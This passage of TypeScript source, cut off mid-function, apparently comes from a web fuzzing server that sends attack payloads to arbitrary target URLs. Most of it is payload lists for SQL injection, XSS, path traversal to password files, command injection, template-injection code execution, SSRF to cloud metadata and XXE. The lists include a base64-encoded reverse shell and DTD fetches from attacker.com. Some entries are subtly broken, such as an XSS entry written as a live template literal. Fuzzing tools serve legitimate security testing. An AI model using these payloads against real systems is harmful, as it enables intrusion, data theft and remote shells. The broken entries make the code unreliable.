/**
 * Fuzzing Engine - Production Ready
 * Professional Security Testing Tool (Similar to WFuzz, FFUF, Burp Intruder)
 * 
 * REAL Functionality:
 * - Makes actual HTTP requests with mutated payloads to target URLs
 * - Detects anomalies in responses that indicate potential vulnerabilities
 * - Supports multiple mutation types: SQLi, XSS, path traversal, command injection, etc.
 * - Concurrent request handling for efficient scanning
 * - Response classification based on status codes, timing, and content analysis
 * 
 * Port: 3031
 * Runtime: Bun
 */

import { serve } from 'bun';

// ============================================================================
// Types and Interfaces
// ============================================================================

/** Payload types supported by the fuzzer */
export enum FuzzType {
  URL_PATH = 'URL_PATH',
  QUERY_PARAM = 'QUERY_PARAM',
  POST_DATA = 'POST_DATA',
  HEADER = 'HEADER',
  JSON_FIELD = 'JSON_FIELD',
  FORM_FIELD = 'FORM_FIELD'
}

/** Mutation types for fuzzing */
export enum MutationType {
  SQL_INJECTION = 'sql-injection',
  XSS = 'xss',
  PATH_TRAVERSAL = 'path-traversal',
  COMMAND_INJECTION = 'command-injection',
  SPECIAL_CHARS = 'special-chars',
  FORMAT_STRING = 'format-string',
  NULL_BYTES = 'null-bytes',
  BUFFER_OVERFLOW = 'buffer-overflow',
  SSTI = 'ssti',           // Server-Side Template Injection
  SSRF = 'ssrf',           // Server-Side Request Forgery
  OPEN_REDIRECT = 'open-redirect',
  LDAP_INJECTION = 'ldap-injection',
  XXE = 'xxe',             // XML External Entity
  ALL = 'all'
}

/** Response classification based on anomaly detection */
export enum ResponseClassification {
  NORMAL = 'NORMAL',
  INTERESTING = 'INTERESTING',
  SUSPICIOUS = 'SUSPICIOUS',
  VULNERABLE = 'VULNERABLE',
  ERROR = 'ERROR'
}

/** Anomaly types detected during fuzzing */
export type AnomalyType =
  | 'server-error'        // 5xx responses
  | 'client-error'        // 4xx responses (interesting ones)
  | 'slow-response'       // Time-based anomaly
  | 'large-response'      // Size anomaly
  | 'small-response'      // Size anomaly
  | 'reflection'          // Input reflected in output
  | 'error-message'       // Error messages containing input
  | 'redirect-anomaly'    // Unexpected redirects
  | 'connection-error'    // Connection failures
  | 'status-change';      // Different from baseline

/** Fuzzing result for a single payload */
export interface FuzzResult {
  id: string;
  payload: string;
  payloadType: MutationType;
  url: string;
  method: string;
  statusCode: number;
  statusText: string;
  classification: ResponseClassification;
  contentLength: number;
  words: number;
  lines: number;
  responseTime: number;     // milliseconds
  contentType: string | null;
  headers: Record<string, string>;
  redirectUrl: string | null;
  bodyPreview: string;      // First N chars of response body
  timestamp: Date;
  matchedFilters: string[];
  isInteresting: boolean;
  interestReason?: string;
  anomaly?: AnomalyType;
  evidence?: string;         // Evidence of vulnerability
  severity?: 'critical' | 'high' | 'medium' | 'low' | 'info';
}

/** Fuzzing session configuration */
export interface FuzzConfig {
  sessionId?: string;
  targetUrl: string;
  method?: 'GET' | 'POST' | 'PUT' | 'PATCH' | 'DELETE' | 'HEAD' | 'OPTIONS';
  
  // Payload configuration
  mutations?: MutationType[];
  customPayloads?: string[];
  
  // Position configuration (where to inject)
  position?: string;         // Parameter name or header name
  positionIndex?: number;    // For URL path segments
  
  // Request configuration
  headers?: Record<string, string>;
  body?: string | Record<string, unknown>;
  contentType?: string;
  
  // Baseline request (for comparison)
  baselinePayload?: string;
  
  // Filtering options
  filterStatusCodes?: number[];
  excludeStatusCodes?: number[];
  filterSize?: { min?: number; max?: number };
  filterWords?: { min?: number; max?: number };
  filterLines?: { min?: number; max?: number };
  filterResponseTime?: { min?: number; max?: number };
  
  // Execution options
  concurrency?: number;
  timeout?: number;
  delay?: number;            // Delay between requests (ms)
  followRedirects?: boolean;
  
  // Output options
  showBodyPreview?: boolean;
  bodyPreviewLength?: number;
  autoClassify?: boolean;
}

/** Session information */
export interface FuzzSession {
  id: string;
  config: FuzzConfig;
  status: 'created' | 'running' | 'completed' | 'stopped' | 'error';
  startTime: Date;
  endTime?: Date;
  totalPayloads: number;
  completedPayloads: number;
  results: FuzzResult[];
  errors: string[];
  statistics: SessionStatistics;
}

/** Session statistics summary */
export interface SessionStatistics {
  totalRequests: number;
  successfulRequests: number;
  failedRequests: number;
  averageResponseTime: number;
  minResponseTime: number;
  maxResponseTime: number;
  averageContentLength: number;
  byStatusCode: Record<number, number>;
  byClassification: Record<ResponseClassification, number>;
  interestingCount: number;
  suspiciousCount: number;
  vulnerableCount: number;
  duration: number;
  requestsPerSecond: number;
}

/** Dashboard statistics */
export interface DashboardStats {
  activeSessions: number;
  totalSessions: number;
  totalRequests: number;
  totalFindings: number;
  averageRps: number;
  uptime: number;
}

// ============================================================================
// REAL Payload Sets - These are actual attack payloads used in security testing
// ============================================================================

/**
 * SQL Injection payloads - Tests for SQL injection vulnerabilities
 * These payloads attempt to manipulate SQL queries through user input
 */
const SQL_INJECTION_PAYLOADS: string[] = [
  // Basic injections
  "'",
  "''",
  '"',
  '""',
  "' OR '1'='1",
  "' OR '1'='1' --",
  "' OR '1'='1' /*",
  "' OR 1=1 --",
  "' OR 1=1#",
  "admin'--",
  "admin' #",
  "' UNION SELECT NULL--",
  "' UNION SELECT NULL,NULL--",
  "' UNION SELECT NULL,NULL,NULL--",
  "1' ORDER BY 1--",
  "1' ORDER BY 2--",
  "1' ORDER BY 3--",
  "1' ORDER BY 10--",
  "' AND 1=1--",
  "' AND 1=2--",
  "' AND '1'='1",
  "' AND '1'='2",
  "'; DROP TABLE users; --",
  "'; INSERT INTO users VALUES('hacked','hacked'); --",
  
  // Error-based detection
  "1 AND EXTRACTVALUE(1,CONCAT(0x7e,(SELECT VERSION())))",
  "1 AND UPDATEXML(1,CONCAT(0x7e,(SELECT VERSION())),1)",
  "' AND extractvalue(1,concat(0x7e,(SELECT database())))--",
  "' AND updatexml(1,concat(0x7e,(SELECT user())),1)--",
  
  // Time-based blind (detect via slow response)
  "1; WAITFOR DELAY '0:0:5'--",
  "'; SLEEP(5)--",
  "BENCHMARK(10000000,SHA1('test'))",
  "' AND SLEEP(5)--",
  "1' AND IF(1=1,SLEEP(5),0)--",
  "'; SELECT SLEEP(5);--",
  
  // Stacked queries
  "'; SELECT * FROM information_schema.tables;--",
  
  // Comment variations
  "-- -",
  "#",
  "/*",
  "/**/",
  "!--",
  
  // Numeric bypasses
  "1 OR 1=1",
  "1 AND 1=1",
  
  // Parentheses bypass
  "') OR ('1'='1",
  "')) OR (('1'='1",
  
  // Hex encoding
  "0x27",
];

/**
 * XSS payloads - Tests for Cross-Site Scripting vulnerabilities
 * These payloads attempt to inject JavaScript into responses
 */
const XSS_PAYLOADS: string[] = [
  // Basic script injection
  '<script>alert(1)</script>',
  '<script>alert(document.cookie)</script>',
  '<img src=x onerror=alert(1)>',
  '<svg onload=alert(1)>',
  '<body onload=alert(1)>',
  '<iframe src="javascript:alert(1)">',
  '<input onfocus=alert(1) autofocus>',
  '<marquee onstart=alert(1)>',
  '<details open ontoggle=alert(1)>',
  '<video><source onerror=alert(1)>',
  '<audio src=x onerror=alert(1)>',
  
  // Event handlers with context
  '"><img src=x onerror=alert(1)>',
  "'-alert(1)-'",
  '`-alert(1)-`',
  
  // Case variation bypasses
  '<ScRiPt>alert(1)</ScRiPt>',
  '<IMG SRC=x ONERROR=alert(1)>',
  '<img src=x oNeRrOr=alert(1)>',
  
  // Whitespace variations
  '<svg/onload=alert(1)>',
  '<svg\tonload=alert(1)>',
  '<svg\nonload=alert(1)>',
  '<svg\ronload=alert(1)>',
  
  // HTML entity encoding
  '&#60;script&#62;alert(1)&#60;/script&#62;',
  '&#x3C;script&#x3E;alert(1)&#x3C;/script&#x3E;',
  
  // JavaScript URIs
  'javascript:alert(1)',
  'data:text/html,<script>alert(1)</script>',
  
  // DOM-based
  '#<script>alert(1)</script>',
  
  // Template literal injection
  `${alert(1)}`,
  
  // Server-side template injection indicators
  '{{constructor.constructor("return this")()}}',
  "#{constructor.constructor('return this')()}",
  '${7*7}',
  '#{7*7}',
  
  // Mutation XSS
  '<noscript><p title="</noscript><img src=x onerror=alert(1)">',
  
  // Without parentheses (filter bypass)
  '<img src=x onerror=window[`aler`+`t`](1)>',
  '<img src=x onerror=top[`al`+`ert`](1)>',
  '<svg onload=window[`aler`+`t`](document.domain)>',
  
  // Polyglot attempts
  'jaVasCript:/*-/*\`/*\\`/*\'/*"/**/(/* */oNcLiCk=alert() )//%0D%0A%0d%0a//</stYle/</titLe/</teXtarEa/</scRipt/--!>\\x3csVg/<sVg/oNloAd=alert()//>\\x3e',
  
  // HTML entities
  '&lt;script&gt;alert(1)&lt;/script&gt;',
];

/**
 * Path Traversal payloads - Tests for Local File Inclusion (LFI)
 * These attempt to access files outside the web root
 */
const PATH_TRAVERSAL_PAYLOADS: string[] = [
  // Basic traversal
  '../',
  '..\\',
  '../..',
  '../../',
  '..../',
  '....//',
  
  // URL encoded
  '%2e%2e%2f',
  '%2e%2e/',
  '..%2f',
  '%2e%2e%5c',
  '..%5c',
  
  // Double encoding
  '%252e%252e%252f',
  '%252e%252e/',
  '..%252f',
  
  // UTF-8 encoding
  '%c0%ae%c0%ae%c0%af',
  '%c0%ae%c0%ae/',
  '..%c0%af',
  
  // With null bytes (legacy)
  '../%00/',
  '..%00/',
  '%00/../',
  
  // Common targets
  '../etc/passwd',
  '../etc/shadow',
  '../etc/hosts',
  '../proc/self/environ',
  '../var/log/apache2/error.log',
  '../windows/system32/drivers/etc/hosts',
  
  // Windows specific
  '..\\..\\..\\windows\\system32\\config\\sam',
  '..\\..\\windows\\win.ini',
  '..\\..\\boot.ini',
  
  // PHP wrappers (for LFI to RCE)
  'php://filter/read=convert.base64-encode/resource=index.php',
  'php://input',
  'data://text/plain;base64,SGVsbG8=',
  'expect://id',
  
  // Java/Servlet targets
  'WEB-INF/web.xml',
  'META-INF/MANIFEST.MF',
  
  // Null byte terminated
  '../../../etc/passwd%00',
  '../../../etc/passwd%00.jpg',
  
  // Deep traversal
  '../../../../../../etc/passwd',
  '../../../../../../etc/shadow',
  '....//....//....//etc/passwd',
  '....//....//....//etc/shadow',
];

/**
 * Command Injection payloads - Tests for OS command execution
 * These attempt to execute system commands through user input
 */
const COMMAND_INJECTION_PAYLOADS: string[] = [
  // Basic Unix commands
  '; ls',
  '| ls',
  '$(ls)',
  '`ls`',
  '&& ls',
  '|| ls',
  
  // Information disclosure commands
  '; cat /etc/passwd',
  '| cat /etc/passwd',
  '$(cat /etc/passwd)',
  '`cat /etc/passwd`',
  '; whoami',
  '| whoami',
  '$(whoami)',
  '`whoami`',
  '; id',
  '| id',
  '$(id)',
  '`id`',
  '; pwd',
  '| pwd',
  '; uname -a',
  '| uname -a',
  
  // Windows commands
  '& dir',
  '| dir',
  '& type C:\\Windows\\win.ini',
  '| type C:\\Windows\\win.ini',
  '& whoami',
  '& systeminfo',
  '& net user',
  '& ipconfig /all',
  
  // Time-based blind (detect via response time)
  '; sleep 5',
  '| sleep 5',
  '& ping -c 10 127.0.0.1 &',
  '`sleep 10`',
  
  // Newline injection
  '%0als',
  '%0acat /etc/passwd',
  '%0aid',
  
  // IFS manipulation
  '${IFS}ls',
  '{ls,}',
  
  // Environment variable exposure
  '$PATH',
  '$HOME',
  
  // Chained commands
  '|| true',
  '&& true',
  '; true',
  
  // Base64 encoded reverse shell (example pattern)
  'echo YmFzaCAtaSA+JiAvZGV2L3RjcC8xMC4wLjIuMS80NDQ0IDA+Jg==|base64 -d|bash',
  
  // PHP-specific command functions
  '; system("id");',
  '; exec("id");',
  '; shell_exec("id");',
  '; passthru("id");',
  
  // Python-specific
  '__import__("os").system("id")',
  'subprocess.check_output("id",shell=True)',
];

/**
 * Special character payloads - Tests for input validation issues
 */
const SPECIAL_CHAR_PAYLOADS: string[] = [
  // Null byte
  '%00',
  '\x00',
  
  // Quotes and escapes
  "'",
  '"',
  '`',
  '\\',
  
  // Brackets and braces
  '(',
  ')',
  '[',
  ']',
  '{',
  '}',
  
  // Operators
  '+',
  '-',
  '*',
  '/',
  '=',
  '%',
  '^',
  '~',
  
  // Comparison operators
  '<',
  '>',
  '!',
  '?',
  ':',
  ';',
  ',',
  '.',
  '@',
  
  // Whitespace characters
  ' ',
  '\t',
  '\n',
  '\r',
  '\f',
  '\v',
  
  // URL-encoded special chars
  '%20',
  '%09',
  '%0a',
  '%0d',
  
  // HTML special characters
  '&lt;',
  '&gt;',
  '&amp;',
  '&quot;',
  '&#39;',
  
  // Unicode
  '%uffff',
  '%ufffd',
  '%u0000',
  
  // Double characters (test for parsing issues)
  "''",
  '""',
  '()',
  '{}',
  '[]',
  '--',
  '++',
  '**',
  
  // Comments
  '/*',
  '*/',
  '#',
  ';--',
  
  // Format string specifiers
  '%s',
  '%n',
  '%x',
  '%d',
  '%p',
  '%08x',
  
  // Path separators
  '/',
  '\\',
  '//',
  '\\\\',
];

/**
 * Format String payloads - Tests for format string vulnerabilities
 */
const FORMAT_STRING_PAYLOADS: string[] = [
  '%s%s%s%s%s',
  '%n%n%n%n%n',
  '%p%p%p%p%p',
  '{0}{1}{2}{3}',
  '%08x.%08x.%08x',
  '%1$x.%2$x.%3$x',
  '%*d',
  '%10000d',
  '%.9999f',
  '%hn%hn%hn%hn',
  '%x%x%x%x',
  '%#0123456x%08x%x%s%d%n',
  '%s%p%x%d',
  'AAAAAAA%08x.%08x.%08x.%08x.%08x',
  '\x10\x01\x48\x66\x61\x11\x01\x88\x1c',
];

/**
 * Null Byte payloads - Tests for null byte truncation issues
 */
const NULL_BYTE_PAYLOADS: string[] = [
  '%00',
  '\\x00',
  '\0',
  '%00.jpg',
  '%00.png',
  '%00.gif',
  '%00.html',
  '\x00.php',
  '../file.txt%00',
  '/etc/passwd%00',
  'file%00/.php',
  '....//....//....//etc/passwd%00',
];

/**
 * Buffer Overflow payloads - Tests for size limit issues
 */
const BUFFER_OVERFLOW_PAYLOADS: string[] = [
  'A'.repeat(100),
  'A'.repeat(500),
  'A'.repeat(1000),
  'A'.repeat(5000),
  'A'.repeat(10000),
  'A'.repeat(50000),
  'A'.repeat(100000),
  '0'.repeat(1000),
  '%41'.repeat(50).slice(0, -1),  // URL-encoded A x 99
  'A'.repeat(255),
  'A'.repeat(256),
  'A'.repeat(257),
  'A'.repeat(512),
  'A'.repeat(1024),
  'A'.repeat(2048),
  'A'.repeat(4096),
  'A'.repeat(8192),
  // Pattern-based overflows
  'AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA',
  'ABCD' + 'A'.repeat(1000),
  // Unicode overflow
  '\uFFFF'.repeat(100),
  // Special char overflow
  '!@#$%^&*()'.repeat(50),
];

/**
 * Server-Side Template Injection (SSTI) payloads
 */
const SSTI_PAYLOADS: string[] = [
  // Jinja2/Python
  '{{7*7}}',
  '{{7*"7"}}',
  '{{config}}',
  '{{self.__init__.__globals__}}',
  '{{"".__class__.__mro__[1].__subclasses__()}}',
  '{% for c in [].__class__.__base__.__subclasses__() %}{{c}}{% endfor %}',
  "{{''.__class__.__mro__[1].__subclasses__()[40]('/etc/passwd').read()}}",
  
  // Twig/PHP
  '{{_self.env.display("id")}}',
  '{{["id"]|filter("system")}}',
  
  // Freemarker/Java
  "${\"freemarker.template.utility.Execute\"?new()(\"id\")}",
  '<#assign ex="freemarker.template.utility.Execute"?new()>${ex("id")}',
  
  // Velocity/Java
  '#set($x=\'\')##',
  '#set($rt=$x.class.forName(\'java.lang.Runtime\'))##',
  '#set($chr=$x.class.forName(\'java.lang.Character\'))##',
  '#set($str=$x.class.forName(\'java.lang.String\'))##',
  '#set($ex=$rt.getRuntime().exec(\'id\'))##',
  '$ex.waitFor()##',
  '#set($out=$ex.getInputStream())##',
  '${str.valueOf($chr.valueOf($out.read()))}',
  
  // Smarty/PHP
  '{php}echo `id`;{/php}',
  '{self::getStreamVariables()}',
  
  // Mako/Python
  '<% import os %>${os.popen(\'id\').read()}',
  
  // ERB/Ruby
  '<%= system(\'id\') %>',
  '#{system(\'id\')}',
  
  // General test patterns
  '${7*7}',
  '#{7*7}',
  '${{7*7}}',
  '<%= 7*7 %}',
  '${7*7}',
  '#{7*7}',
  '${"aaaaaaaaaaaaaaaaaaaaaaa"}',
  '#{"aaaaaaaaaaaaaaaaaaaaaaa"}',
  '{{7*7}}',
  'TTL(60)',
  '${TTL(60)}',
  '#{TTL(60)}',
  '{{TTL(60)}}',
  '<%= TTL(60) %>',
];

/**
 * SSRF payloads - Tests for Server-Side Request Forgery
 */
const SSRF_PAYLOADS: string[] = [
  // Internal services
  'http://localhost',
  'http://localhost:80',
  'http://127.0.0.1',
  'http://127.0.0.1:80',
  'http://127.0.0.1:22',
  'http://127.0.0.1:3306',
  'http://127.0.0.1:6379',
  'http://0.0.0.0',
  'http://[::1]',
  'http://0177.0.0.1',
  
  // Bypass techniques
  'http://localdev',
  'http://127.1',
  'http://2130706433',  // Decimal IP for 127.0.0.1
  'http://0x7f000001',   // Hex IP
  'http://0x7f.0.0.1',
  'http://127.0.0.1.nip.io',
  'http://127.0.0.1.xip.io',
  'http://customer1.app.internal',
  'http://metadata.google.internal',
  'http://169.254.169.254/latest/meta-data/',  // AWS metadata
  'http://169.254.169.254/latest/user-data/',
  'http://100.100.100.200/latest/meta-data/',   // Alibaba Cloud
  
  // URL parsing tricks
  'http://google.com@127.0.0.1',
  'http://google.com#@127.0.0.1',
  'http://127.0.0.1#google.com',
  'http://127.0.0.1\.google.com',
  'http://google.com\@127.0.0.1',
  
  // Protocol smuggling
  'file:///etc/passwd',
  'file:///etc/passwd',
  'dict://127.0.0.1:11211/stat',
  'gopher://127.0.0.1:25/',
  'ftp://127.0.0.1:21/',
  
  // DNS rebinding patterns
  'http://attacker.com/#@internal.service',
  'http://internal.service@attacker.com',
  
  // Redirect-based
  'https://bit.ly/test',
  'https://tinyurl.com/test',
  'https://goo.gl/test',
];

/**
 * Open Redirect payloads
 */
const OPEN_REDIRECT_PAYLOADS: string[] = [
  '//evil.com',
  '///evil.com',
  '//evil.com/%2f..',
  '/\\/evil.com',
  'https://evil.com',
  '//evil.com',
  '//evil.com/path',
  '/redirect?url=https://evil.com',
  '/redirect?url=//evil.com',
  '/redirect?url=/\\evil.com',
  '/redirect?url=%0a/javascript:alert(1)',
  '/redirect?url=%0djavascript:alert(1)',
  '/redirect?url=data:text/html,<script>alert(1)</script>',
  '/redirect?url=jAvAsCrIpT:alert(1)',
  'javascript:alert(document.domain)',
  'javascript:alert(1)',
  '\t//evil.com',
  '\n//evil.com',
  '\r//evil.com',
  'https:evil.com',
  'https:/evil.com',
  'https:\\evil.com',
  '////evil.com',
  'https://evil.com@legit.com',
  'https://legit.com@evil.com',
  '/\evil.com',
  '\/\/evil.com',
  'https:// legitimate.com',
  'https:// .evil.com',
  '%2f%2fevil.com',
  '%2f%2fevil.com%2f',
  '%0d%0aLocation:%20https://evil.com',
  '%0d%0alocation:%20https://evil.com',
];

/**
 * LDAP Injection payloads
 */
const LDAP_INJECTION_PAYLOADS: string[] = [
  '*',
  ')(|(uid=*',
  '*)(&(uid=*',
  '*)(uid=*))(|(uid=*',
  'admin)(|(password=*',
  '*)(cn=*))(|(cn=*',
  ')(password=*))',
  '*)(objectClass=*',
  '*)(objectClass=*))(|(objectClass=*',
  '*))(&(|(cn=',
  '*)(uid=*)(objectClass=*))(|(uid=*',
  'admin))(&(|',
  '*)(!(objectClass=*',
  ')(|(password=*',
  '*(|(mail=*',
  '*)(|(objectclass=*',
  '(cn=*))(|(cn=*',
  '(objectClass=*))(|(objectClass=*',
  // Blind LDAP injection
  ')(uid=*))(&(uid=1',
  '*)(uid=foo)(fakePassword=*))',
  // Login bypass
  '*)(uid=*))(uid=*))(*',
  'admin)(|(password=password)',
  '*)(&(cn=*',
  '*)(cn=*))(|(cn=*',
];

/**
 * XXE payloads - XML External Entity injection
 */
const XXE_PAYLOADS: string[] = [
  // Basic entity test
  '<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><root>&xxe;</root>',
  '<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/shadow">]><root>&xxe;</root>',
  '<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///windows/win.ini">]><root>&xxe;</root>',
  
  // Parameter entities
  '<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY % xxe SYSTEM "file:///etc/passwd">%xxe;]><root></root>',
  
  // External DTD
  '<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY % xxe SYSTEM "http://attacker.com/evil.dtd">%xxe;]><root></root>',
  
  // UTF-7 encoded
  '+ADw-!DOCTYPE foo [+ADw-!ENTITY xxe SYSTEM "file:///etc/passwd"+AD4-]+ADw-root+AD4-&xxe;+ADw-/root+AD4-',
  
  // Base64 encoded wrapper
  '<?xml version="1.0" encoding="utf-8"?><!DOCTYPE data [<!ENTITY file SYSTEM "php://filter/read=convert.base64-encode/resource=/etc/passwd">]><data>&file;</data>',
  
  // Entity expansion (billion laughs variant)
  '<?xml version="1.0"?><!DOCTYPE lolz [<!ENTITY lol "lol"><!ENTITY lol2 "&lol;&lol;"><!ENTITY lol3 "&lol2;&lol2;"><!ENTITY lol4 "&lol3;&lol3;">]><lolz>&lol4;</lolz>',
  
  // SOAP envelope
  '<?xml version="1.0"?><soap:Envelope xmlns:soap="http://schemas.xmlsoap.org/soap/envelope/"><soap:Body><!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><test>&xxe;</test></soap:Body></soap:Envelope>',
  
  // SVG vector
  '<?xml version="1.0" standalone="no"?><!DOCTYPE svg PUBLIC "-//W3C//DTD SVG 1.1//EN" "http://www.w3.org/Graphics/SVG/1.1/DTD/svg11.dtd"[<!ENTITY xxe SYSTEM "file:///etc/passwd">]><svg xmlns="http://www.w3.org/2000/svg">&xxe;</svg>',
  
  // OOB (Out of Band) XXE
  '<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY % xxe SYSTEM "http://ATTACKER.COM/xxe.dtd">%xxe;]><root>test</root>',
  '<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY % file SYSTEM "php://filter/read=convert.base64-encode/resource=/etc/passwd"><!ENTITY % dtd SYSTEM "http://ATTACKER.COM/evil.dtd">%dtd;]><root></root>',
];

// ============================================================================
// Payload Registry
// ============================================================================

/** Map of mutation types to their payload sets */
const PAYLOAD_REGISTRY: Record<MutationType, string[]> = {
  [MutationType.SQL_INJECTION]: SQL_INJECTION_PAYLOADS,
  [MutationType.XSS]: XSS_PAYLOADS,
  [MutationType.PATH_TRAVERSAL]: PATH_TRAVERSAL_PAYLOADS,
  [MutationType.COMMAND_INJECTION]: COMMAND_INJECTION_PAYLOADS,
  [MutationType.SPECIAL_CHARS]: SPECIAL_CHAR_PAYLOADS,
  [MutationType.FORMAT_STRING]: FORMAT_STRING_PAYLOADS,
  [MutationType.NULL_BYTES]: NULL_BYTE_PAYLOADS,
  [MutationType.BUFFER_OVERFLOW]: BUFFER_OVERFLOW_PAYLOADS,
  [MutationType.SSTI]: SSTI_PAYLOADS,
  [MutationType.SSRF]: SSRF_PAYLOADS,
  [MutationType.OPEN_REDIRECT]: OPEN_REDIRECT_PAYLOADS,
  [MutationType.LDAP_INJECTION]: LDAP_INJECTION_PAYLOADS,
  [MutationType.XXE]: XXE_PAYLOADS,
  [MutationType.ALL]: [
    ...SQL_INJECTION_PAYLOADS.slice(0, 15),
    ...XSS_PAYLOADS.slice(0, 15),
    ...PATH_TRAVERSAL_PAYLOADS.slice(0, 15),
    ...COMMAND_INJECTION_PAYLOADS.slice(0, 10),
    ...SPECIAL_CHAR_PAYLOADS,
    ...FORMAT_STRING_PAYLOADS,
    ...NULL_BYTE_PAYLOADS,
    ...BUFFER_OVERFLOW_PAYLOADS.slice(0, 5),
    ...SSTI_PAYLOADS.slice(0, 10),
    ...SSRF_PAYLOADS.slice(0, 10),
    ...OPEN_REDIRECT_PAYLOADS.slice(0, 10),
  ],
};

// ============================================================================
// Utility Functions
// ============================================================================

function generateId(): string {
  return `fuzz-${Date.now()}-${Math.random().toString(36).substring(2, 10)}`;
}

function getTimestamp(): string {
  return new Date().toISOString();
}

function truncate(str: string, maxLength: number = 300): string {
  if (!str) return '';
  return str.length > maxLength ? str.substring(0, maxLength) + '...' : str;
}

function countWords(text: string): number {
  if (!text) return 0;
  return text.split(/\s+/).filter(w => w.length > 0).length;
}

function countLines(text: string): number {
  if (!text) return 0;
  return text.split('\n').length;
}

// ============================================================================
// Real HTTP Request Function
// ============================================================================

interface HttpResponse {
  status: number;
  statusText: string;
  headers: Record<string, string>;
  body: string;
  time: number;
  contentLength: number;
  redirectedUrl?: string;
}

/**
 * Make a REAL HTTP request with the given parameters
 * Returns detailed response information for analysis
 */
async function makeRealRequest(
  url: string,
  method: string,
  options: {
    headers?: Record<string, string>;
    body?: string;
    timeout?: number;
    followRedirects?: boolean;
  } = {}
): Promise<HttpResponse> {
  const startTime = Date.now();
  const controller = new AbortController();
  const timeoutId = setTimeout(() => controller.abort(), options.timeout || 15000);

  try {
    const defaultHeaders: Record<string, string> = {
      'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36',
      'Accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8',
      'Accept-Language': 'en-US,en;q=0.5',
      'Accept-Encoding': 'identity',  // Don't compress so we can measure real sizes
      'Cache-Control': 'no-cache',
      'Pragma': 'no-cache',
      ...options.headers,
    };

    const fetchOptions: RequestInit = {
      method,
      signal: controller.signal,
      redirect: options.followRedirects ? 'follow' : 'manual',
      headers: defaultHeaders,
    };

    if (options.body && method !== 'GET' && method !== 'HEAD') {
      fetchOptions.body = options.body;
    }

    const response = await fetch(url, fetchOptions);
    const elapsed = Date.now() - startTime;
    const body = await response.text();

    const headers: Record<string, string> = {};
    response.headers.forEach((value, key) => {
      headers[key.toLowerCase()] = value;
    });

    let redirectedUrl: string | undefined;
    if (response.type === 'opaqueredirect') {
      redirectedUrl = 'Redirected (opaque)';
    }

    const headerLength = parseInt(headers['content-length'] || '0', 10);
    const contentLength = headerLength > 0 ? headerLength : body.length;

    return {
      status: response.status,
      statusText: response.statusText,
      headers,
      body,
      time: elapsed,
      contentLength,
      redirectedUrl,
    };
  } catch (error: unknown) {
    const elapsed = Date.now() - startTime;
    const err = error as Error;
    
    if (err.name === 'AbortError') {
      throw new Error(`Request timeout after ${options.timeout || 15000}ms`);
    }
    
    throw error;
  } finally {
    clearTimeout(timeoutId);
  }
}

// ============================================================================
// URL Building Functions
// ============================================================================

/**
 * Build URL with payload injected at the specified position
 */
function buildUrlWithPayload(
  baseUrl: string,
  method: string,
  position: string | undefined,
  payload: string,
  contentType?: string
): { url: string; body?: string; headers?: Record<string, string> } {
  try {
    const urlObj = new URL(baseUrl);

    if (method === 'GET' || method === 'HEAD') {
      // For GET requests, inject into query parameter
      if (position) {
        urlObj.searchParams.set(position, payload);
      } else {
        // If no position specified, append as query param
        urlObj.searchParams.set('input', payload);
      }
      return { url: urlObj.toString() };
    } else {
      // For POST/PUT/PATCH, handle different content types
      if (contentType?.includes('application/json')) {
        // JSON body injection
        const jsonBody = position ? { [position]: payload } : { input: payload };
        return {
          url: urlObj.toString(),
          body: JSON.stringify(jsonBody),
          headers: { 'Content-Type': 'application/json' },
        };
      } else if (contentType?.includes('application/x-www-form-urlencoded')) {
        // Form data injection
        const formData = position ? `${position}=${encodeURIComponent(payload)}` : `input=${encodeURIComponent(payload)}`;
        return {
          url: urlObj.toString(),
          body: formData,
          headers: { 'Content-Type': 'application/x-www-form-urlencoded' },
        };
      } else {
        // Default form data
        const formData = position ? `${position}=${encodeURIComponent(payload)}` : `input=${encodeURIComponent(payload)}`;
        return {
          url: urlObj.toString(),
          body: formData,
          headers: { 'Content-Type': 'application/x-www-form-urlencoded' },
        };
      }
    }
  } catch {
    // If URL parsing fails, just append payload
    return { url: `${baseUrl}${baseUrl.includes('?') ? '&' : '?'}input=${encodeURIComponent(payload)}` };
  }
}

/**
 * Build URL for path-based fuzzing (directory/file brute forcing)
 */
function buildPathUrl(baseUrl: string, payload: string): string {
  try {
    const urlObj = new URL(baseUrl);
    // Replace last path segment or add new one
    const pathname = urlObj.pathname.endsWith('/') 
      ? urlObj.pathname + payload 
      : urlObj.pathname.replace(/\/[^\/]*$/, '/') + payload;
    urlObj.pathname = pathname;
    return urlObj.toString();
  } catch {
    return `${baseUrl.replace(/\/$/, '')}/${payload}`;
  }
}

// ============================================================================
// Anomaly Detection Functions (REAL Analysis)
// ============================================================================

interface AnomalyDetection {
  type: AnomalyType;
  severity: 'critical' | 'high' | 'medium' | 'low' | 'info';
  reason: string;
  evidence?: string;
}

interface BaselineData {
  statusCode: number;
  contentLength: number;
  words: number;
  lines: number;
  responseTime: number;
}

/**
 * Detect anomalies in HTTP response compared to baseline
 * This is where we identify potential vulnerabilities
 */
function detectAnomalies(
  response: HttpResponse,
  baseline: BaselineData | null,
  payload: string
): AnomalyDetection[] {
  const anomalies: AnomalyDetection[] = [];

  // Status code anomalies
  if (response.status >= 500) {
    anomalies.push({
      type: 'server-error',
      severity: 'medium',
      reason: `Server error (${response.status}) - possible crash or unhandled exception`,
    });
  }

  if (response.status === 422 || response.status === 400) {
    // Check if this is interesting (might indicate input reached backend logic)
    if (payload.includes("'") || payload.includes('"') || payload.includes('<')) {
      anomalies.push({
        type: 'client-error',
        severity: 'low',
        reason: `Input rejection (${response.status}) - payload may have reached backend`,
      });
    }
  }

  // Time-based anomalies (could indicate blind injection)
  if (response.time > 10000) {
    anomalies.push({
      type: 'slow-response',
      severity: 'high',
      reason: `Slow response (${response.time}ms) - possible time-based blind injection`,
